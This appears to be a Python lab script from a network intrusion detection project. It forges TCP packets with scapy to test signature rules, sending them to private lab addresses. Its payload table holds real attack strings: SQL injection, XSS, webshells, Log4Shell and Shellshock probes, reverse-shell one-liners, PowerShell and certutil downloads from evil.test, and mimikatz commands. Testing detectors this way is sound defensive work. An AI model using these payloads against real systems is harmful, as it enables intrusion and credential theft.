"""
attacks/web_payloads.py — bibliothèque des attaques applicatives "signature de
contenu" détectées par le NIDS (reconnaissance web, SQLi, XSS, traversée de
répertoire/LFI/RFI, injection de commandes, dépôt de webshell, exploitation de
CVE connues, reverse shell, C2/malware, cryptominage, violations de politique).

Chaque motif forge UN paquet TCP (PSH+ACK) contenant l'octet exact attendu par
config/signatures.rules, envoyé directement au niveau IP — aucun serveur réel
n'a besoin d'écouter côté cible : seul le contenu observé sur le fil compte
pour la détection par signature (c'est le même principe que syn_flood.py).

Usage :
    sudo python -m attacks.web_payloads 192.168.56.20 --category SQLi
    sudo python -m attacks.web_payloads 192.168.56.20 --all

Note (voir mémoire, section limites) : le pont réseau Docker ne restitue au
capteur NIDS que le trafic à destination/en provenance du conteneur ids
lui-même (192.168.56.10:8081, cible de démonstration en clair) — le trafic
vers target-ubuntu/target-2 n'est, lui, pas garanti visible du capteur.
"""
import argparse
import sys
import time

from scapy.all import IP, TCP, Raw, send, conf

conf.verb = 0

# Catégorie -> liste de (repère SID, motif exact de config/signatures.rules)
PAYLOADS: dict[str, list[tuple[str, str]]] = {
    "Recon-Web": [
        ("2006", "nikto"),
        ("2101", "sqlmap"),
        ("2102", "nmap scripting engine"),
        ("2103", "nessus"),
        ("2104", "acunetix"),
        ("2105", "wpscan"),
        ("2106", "dirbuster"),
        ("2107", "gobuster"),
        ("2108", "masscan"),
        ("2109", "/phpmyadmin"),
        ("2110", "/wp-login.php"),
        ("2111", "/.env"),
        ("2112", "/.git/"),
        ("2113", "/actuator"),
        ("2114", "/manager/html"),
    ],
    "SQLi": [
        ("2001", "' or '1'='1"),
        ("2002", "union select"),
        ("2201", "' or 1=1--"),
        ("2202", "union all select"),
        ("2203", "information_schema"),
        ("2204", "sleep("),
        ("2205", "benchmark("),
        ("2206", "waitfor delay"),
        ("2207", "xp_cmdshell"),
        ("2208", "load_file("),
        ("2209", "into outfile"),
        ("2210", "admin'--"),
        ("2211", "extractvalue("),
        ("2212", "updatexml("),
    ],
    "XSS": [
        ("2301", "<script"),
        ("2302", "javascript:"),
        ("2303", "onerror="),
        ("2304", "onload="),
        ("2305", "<img src=x"),
        ("2306", "document.cookie"),
        ("2307", "<svg/onload"),
        ("2308", "String.fromCharCode("),
    ],
    "Path-Traversal": [
        ("2004", "../../"),
        ("2401", "/etc/passwd"),
        ("2402", "/proc/self/environ"),
        ("2403", "php://filter"),
        ("2404", "php://input"),
        ("2405", "data://text/plain"),
        ("2406", "%2e%2e%2f"),
        ("2407", "..\\..\\"),
        ("2408", "c:\\windows\\win.ini"),
    ],
    "Cmd-Injection": [
        ("2501", ";cat /etc/passwd"),
        ("2502", "$(id)"),
        ("2503", "`id`"),
        ("2504", "&& whoami"),
        ("2505", "|whoami"),
        ("2506", ";wget http://evil.test/x"),
        ("2507", ";curl http://evil.test/x"),
    ],
    "Shell-Upload": [
        ("2003", "<?php"),
        ("2601", "eval($_POST[0])"),
        ("2602", "system($_GET[0])"),
        ("2603", "passthru($_GET[0])"),
        ("2604", "shell_exec($_GET[0])"),
        ("2605", "base64_decode(x)"),
        ("2606", "c99shell"),
        ("2607", "r57shell"),
        ("2608", "b374k"),
        ("2609", "Runtime.getRuntime().exec(x)"),
        ("2610", "<%eval"),
    ],
    "Exploit": [
        ("2701", "${jndi:ldap://evil.test/a}"),
        ("2703", "() { :;}; echo vulnerable"),
        ("2704", "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"),
        ("2706", "%{(#_='multipart/form-data')}"),
        ("2707", "http://169.254.169.254/latest/meta-data/"),
        ("2708", "file:///etc/passwd"),
        ("2709", "rO0AB"),
        ("2710", "AAEAAAD/////"),
    ],
    "Reverse-Shell": [
        ("2005", "/bin/bash -i"),
        ("2801", "bash -i >& /dev/tcp/192.168.56.40/4444 0>&1"),
        ("2803", "nc -e /bin/sh 192.168.56.40 4444"),
        ("2804", "ncat -e /bin/sh 192.168.56.40 4444"),
        ("2805", "mkfifo /tmp/f"),
        ("2806", "import socket,subprocess,os"),
        ("2807", "/bin/sh -i"),
        ("2808", "New-Object Net.Sockets.TCPClient"),
    ],
    "Malware-C2": [
        ("2901", "powershell -enc SQBFAFgA"),
        ("2903", "FromBase64String("),
        ("2904", "IEX(New-Object Net.WebClient).DownloadString('http://evil.test/p')"),
        ("2905", "certutil -urlcache -f http://evil.test/p p.exe"),
        ("2906", "bitsadmin /transfer job http://evil.test/p p.exe"),
        ("2907", "sekurlsa::logonpasswords"),
        ("2908", "privilege::debug"),
        ("2909", "meterpreter"),
    ],
    "Cryptominer": [
        ("2910", "stratum+tcp://pool.evil.test:3333"),
        ("2911", "mining.subscribe"),
    ],
    "Policy": [
        ("2912", "Authorization: Basic YWRtaW46YWRtaW4="),
        ("2913", "USER anonymous"),
    ],
}


def send_payload(target, sid, text, port=80):
    body = f"GET /?q={text} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode("latin-1", "ignore")
    pkt = IP(dst=target) / TCP(dport=port, flags="PA") / Raw(load=body)
    send(pkt)
    print(f"[web-payloads] SID-{sid:<5} {text!r}")


def run_category(target, category, port=80, delay=0.15):
    items = PAYLOADS[category]
    print(f"[web-payloads] catégorie {category} ({len(items)} motifs) -> {target}:{port}")
    for sid, text in items:
        send_payload(target, sid, text, port)
        time.sleep(delay)


def run_all(target, port=80, delay=0.15):
    for category in PAYLOADS:
        run_category(target, category, port, delay)
    print("[web-payloads] terminé")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("target", nargs="?", default="192.168.56.20")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--category", choices=list(PAYLOADS), help="une seule catégorie")
    ap.add_argument("--all", action="store_true", help="toutes les catégories")
    args = ap.parse_args()

    if args.category:
        run_category(args.target, args.category, args.port)
    else:
        run_all(args.target, args.port)
